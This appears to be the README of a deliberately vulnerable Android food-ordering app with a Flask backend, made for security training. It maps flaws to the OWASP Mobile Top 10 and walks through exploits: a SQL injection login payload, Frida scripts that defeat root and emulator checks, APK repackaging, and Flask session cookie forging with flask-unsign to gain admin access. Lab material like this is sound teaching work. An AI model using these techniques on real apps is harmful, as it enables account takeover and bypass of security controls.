# Setting up the development environment:
```
1. Download android studio from https://developer.android.com/studio
(general guidelines: https://developer.android.com/studio/install)

2. Create an Android device emulator in "create device" located on
device manager tab on the right side of the Android studio.
Recommended: Pixel 3a API33

3. Clone the github repository and open the frontend folder from
Android Studio -> file -> Open

4. Select the app from the toolbar and launch it by clicking the Run 'app'
or default shitf+F10 shortcut.


```


# OWASP top 10 mobile vulnerabilities and common ground with our application:

```
1. Improper Platform Usage:

    Storing orders in global accessible local file
    Tools such as Drozer can access Android intents without proper authorization
```
```
2.  Insecure Data Storage:

    When the user completes an order the sessionId is saved to external storage that can be manipulated
    with simple text editors, this allows a malicious user to gain access to not only orders he has made
    but all the orders ever completed.

    The order data contains all the information regarding the order i.e. restaurant name, amount, item,
    description and also credit card information.

    Possible vulnerability within the local downloaded PDF for Terms & Services, when file has been tampered
```

```
3. Insecure Communication:

    No TLS verification, leads to potential MiTM attack
```

```
4. Insecure Authentication:

    SQL injection when logging in to the application
    Also in a way, the hard coded credentials within the source code
```

```
5. Insufficient Cryptography:

    Flask uses weak key for secret key, used to sign cookies:
        current key: dev
    Can be used for exploiting API endpoints
```

```
6. Insecure Authorization:

    Insecure authorization includes possibility to tamper the user actor id from the client requests
```

```
7. Poor Code Quality:

    No checks for authenticating any resources.
```

```
8. Code Tampering:

    Root & Emulator detection evasion using Frida
    User could redirect the calls to back-end to another server using MiTM or BurpSuite proxy
```

```
9. Reverse Engineering:

    Hard coded credentials, vulnerable to reverse engineering attempts.
```

```
10. Extraneous Functionality:

    Exposure of back-end methods and vulnerabilities
    User inspects how the back-end communicates with the client and tries to deduct some weak-points from this
    Since communication is important with back-end on the app, some of the logic can be deducted based on front-end.
```



# Vulnerability walk-through

### SQL Injection

Since there is no checking for special characters in the backend, users that know SQL injection can bypass the login by just logging in with an if statement that is always true and using the SQL comment sign --- to bypass rest of the query. For example they could get login access with username: ' or 1=1--- and password: asd.

****

### Insecure data storage

The order information is being saved locally on the external memory of the device, this means that anyone and any program can easily tamper with this file. The file can be found following the next steps:
1. Open the "files" application
2. From the burger menu located on top left open sdk_gphone64_x86_64 (or something equivelant, it should be the 2nd last option.
3. Select Documents
4. You should now see files such as license.pdf and orders.txt, orders.txt is the file that contains the information that can be tampered to see more information than the user should be able to.

****

### Frida Root & Emulator detection evasion

To evade the start up checks, we can start the app from Frida to control the program flow. This way it is possible to alter the return values of functions by modifying them at runtime. To get knowledge of what we are supposed to do, it is advisable to first de compile the .apk file to gain understanding of the inner workings of the checks. So lets start with that first.

#### De compiling the .apk file

To de compile the file first we copy the apk to a new folder. And change the extension to .zip from .apk. There should now be accessible .dex files after extracting the .zip file.

Download the tool dex2jar (guide in the tool setup section) to the same folder as the extracted files.

Open classes.dex files with dex2-jar with command:
```shell
./d2j-dex2jar.sh classes.dex
``` 
Repeat for every classes file and then you will have jar code files as a result.
Now open jd-gui with (your version might differ):
```shell
java -jar jd-gui-1.6.6.jar
``` 
#### Frida exploit

Now we can take a look at the source code of the application and see what we need to do to gain access to the application with rooted or emulated device.

From here we can see that the login activity has a function which checks if the device is rooted. This function checks some super user files and folders, which are not present if the device has not been rooted.
This is our first priority since it is the first function being executed as a check before continuing the other stuff.

The other check after this is the emulator check. This check consists of two parts:

- If the hardware acceleration is turned on from the AndroidManifest.xml 
- If the device has something which marks it as an emulator

If the hardware acceleration is turned on from the manifest, we execute this check. This is one way of disabling this check, along the frida server option, which we utilize with root detection check bypass. AndroidManifest.xml changing will be guided in the next section.

Now that we have the source code, we can start developing the frida JavaScript file, which modifies the runtime environment, allowing us to bypass the root check return values with passing in our own values.

```js
console.log("Inspecting rootPhone function");
setTimeout(function() {
  Java.perform(function () {
    // Use the correct class = package + classname
    var System = Java.use("com.example.namaste.LoginActivity");
    // Set custom implementation for the function to be overwritten
    System.rootPhone.implementation = function () {
      var ret = this.rootPhone();
      // Log the original value of the functions return value
      console.log("Value of original rootPhone function is: '" + ret + "'");
      // Changed value
      var custom_ret = false;
      console.log("Setting return value to: '" + custom_ret + "'");
      // Change the return value
      return custom_ret;
    }
  })
}, 10);
``` 
We can access the emulator check in a similar fashion, but with different class and function being used:
```js
setTimeout(function() {
  console.log("Inspecting inEmulator");
  Java.perform(function () {
    // Use the correct class = package + classname
    var System = Java.use("com.example.namaste.EmulatorDetection");
    // Set custom implementation for the function to be overwritten
    System.inEmulator.implementation = function () {
      var ret = this.inEmulator();
      // Log the original value of the functions return value
      console.log("Value of original inEmulator function is: '" + ret + "'");
      // Changed value
      var custom_ret = false;
      console.log("Setting return value to: '" + custom_ret + "'");
      // Change the return value
      return custom_ret;
    }
  })
}, 10);
```
When these files are run with Frida during the application startup, we can access the app, regardless of the functions being called. This can be done, by having the frida-server running within the Android device. This is also explained in the setup section as well.
To start the frida-server download it from the address specified in the setup and place it to the Android device using adb ```adb push frida-server /data/local/tmp ```.

It then needs proper executable rights with ``` adb shell chmod 777 /data/local/tmp/frida-server ```.
After this it can be run from the /data/local/tmp with ``` ./frida-server ```

To run frida locally on computer, issue command:

```shell
frida -U -f com.example.namaste -l rootcheck_bypass.js -l emulator_bypass.js
```
The -U flag tells frida to use USB device as the destination, and we currently have only one device present. If multiple, one might have to use name of the device instead.
Then we use the package name, which we want to spawn within the Android device. This name must be known, but luckily for us, we can check it from the source code we got earlier.
After this is the scripts we use. These can depend on how many are used, for example we only need to use one, if we only want to bypass the root check. This could be because of the AndroidManifest.xml change, when the emulator check is not activated. Anyway, multiple can be used.
Now we can use the application since we have defeated the checks.

****

### AndroidManifest.xml altering

We can alter the AndroidManifest.xml file, by dissecting the original .apk file and changing the contents of the manifest. Then just repackage the apk and re-sign it before installing it on our device.

This can be done with multiple tools. The easiest we found was a plugin for Vs-code called: APKLab. With this plugin, one can easily disassemble apk file, make needed changes and re compile the file to an apk.
With the plugin the process is simple:
Open the VS Code application and press ```ctrl``` + ```shift``` + ```p``` to open command palette and select APKLab: Open APK.

![openapk_apklabs](https://user-images.githubusercontent.com/55876791/206925081-71386627-33d5-4e66-ab6c-b6383e7f7255.png)


Select the following options:

--only-main-classes & decompile_java

![apklabs_options_decompile](https://user-images.githubusercontent.com/55876791/206925123-9bc02447-d2e7-4c26-8073-d844d972f497.png)

Now we can view and edit the AndroidManifest.xml file before recompiling it to apk again.

![androidmanifest_edit](https://user-images.githubusercontent.com/55876791/206925195-77cdb77b-a8e4-48ea-8909-0d9da16e9635.png)

After modifying the ``` android:hardwareAccelerated="true" ``` to ``` android:hardwareAccelerated="false" ``` we can recompile the apk and sign it so we can install it back to the device.
Right click the apktool.yml file and select APKLAB: Rebuild the APK.

Use the default options:

--use-aapt2

![apkrecompile_options](https://user-images.githubusercontent.com/55876791/206925381-2217a7b3-93d7-45ff-8300-8336cee7bf2b.png)

The plugin will recompile the apk and sign it automatically, so we can go on and install the apk file to our Android device and not have to deal with the emulator check.

The process can also be done with apktool, jadx and jarsigner. This is what the plugin uses as well, only automated solution. The process is the same, using apktool to decompile the apk file:

```shell
apktool d app-debug.apk -o output --only-main-classes
```
Then decompile the apk file to the output as well:

```shell
./bin/jadx -r -q -v -ds output/ app-debug.apk
```
Make the needed changes to the Android Manifest in this part.
And the recompile the apk file.

```shell
apktool b output --use-aapt2
```

```shell
java -jar uber-apk-signer-1.2.1.jar -a output/dist/app-debug.apk --allowResign --overwrite
```

Now we have successfully recompiled and resigned the apk file and can insert it back to the Android device.
It may be necessary to uninstall the old application from the phone, since the signature has changed. This may trigger an error from the mobile phone. Deleting the old application should solve this problem.

This can be done with adb:

```shell
adb uninstall <package_name>
```
Then installing the new apk file to the device (if drag and drop install is not supported)

```shell
adb install <file.apk>
```

****

### Drozer

[Drozer](https://github.com/WithSecureLabs/drozer) is a tool formerly delevoped by F-Secure, that can be used for pentesting vulnerable android application. Drozer manipulates the activities that are inside the Android application. This can be used to bypass different checks or access methods that should not be accessed yet.

Drozer requires both android debug bridge and have a test device that is running the [Drozer agent](https://github.com/WithSecureLabs/drozer-agent). Connect the agent to the drozer server (remember to check your port forwarding) and then open the application.

After that you can use the drozer commands to see all the available options and scanning types you have. If the application has vulnerable activities, you can use them here.

****

### Flask session cookie forging

Our backend webserver Flask uses a weak key for signing the session cookie, which leads to possibility of decrypting the key to alter the session cookie, enabling user to compromise the API.

Install flask-unsign

```shell
pip install flask-unsign
```

Decode session cookie

```shell
flask-unsign --decode --cookie 'eyJpZCI6Mn0.Y5HaAQ.8jw4UmOiTxO4cs2N4qICmc_z5Ko'

{'id': 2}
```

Use some wordlist for dictionary attack on the signing key

Decode Flask cookie

```shell
flask-unsign --wordlist wordlist.txt --unsign --cookie 'eyJpZCI6Mn0.Y5HaAQ.8jw4UmOiTxO4cs2N4qICmc_z5Ko' --no-literal-eval

[*] Session decodes to: {'id': 2}
[*] Starting brute-forcer with 8 threads..
[+] Found secret key after 1 attempts

b'dev'
```

Create own custom value cookie with the discovered secret

```shell
flask-unsign --sign --cookie "{'id': 1}" --secret 'dev'

eyJpZCI6MX0.Y5HeNA.TX7lMJ346BDjv1Yx-KTXCuMkQvQ

```
Send a request to the backend with the forged cookie, and an admin access is granted by the id of 1.